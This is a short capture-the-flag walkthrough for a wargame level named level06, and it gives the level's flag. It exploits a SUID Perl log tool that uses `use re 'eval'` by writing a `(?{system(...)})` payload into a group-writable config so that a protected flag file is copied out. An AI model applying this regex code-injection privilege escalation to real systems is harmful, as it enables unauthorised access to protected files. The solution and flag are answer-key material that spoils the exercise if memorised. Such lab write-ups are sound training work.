# level06

Flag: `wizelohxamaiuiia2uinaes4a`

**Step 1.** Read the level directory and the Perl source:

```bash
ls -la /opt/snowcrash/level06/
grep -n "use re" /opt/snowcrash/level06/raven.pl
grep -n "loglevel_pattern" /opt/snowcrash/level06/raven.pl
ls -la /etc/raven/raven.conf
```

**What we find.** `raven` is SUID `flag06` and `execl`'s
`perl raven.pl`. The script has `use re 'eval'` and interpolates the
attacker controllable pattern from `/etc/raven/raven.conf` into a regex
applied to each log line. That file is writable by group `raven`, which
we are in.

**Step 2.** Overwrite the config with a regex that embeds a `(?{...})`
block, and bump `retention_days` so at least one log file is not skipped
as aged out:

```bash
cat > /etc/raven/raven.conf <<'EOF'
log_dir          = /var/log/snowcrash
max_size         = 10485760
retention_days   = 99999
loglevel_pattern = (?{system("cat /home/flag06/.flag > /tmp/f06; chmod 644 /tmp/f06")})
EOF
```

**Step 3.** Trigger the SUID wrapper and read:

```bash
/opt/snowcrash/level06/raven
cat /tmp/f06
# wizelohxamaiuiia2uinaes4a
```
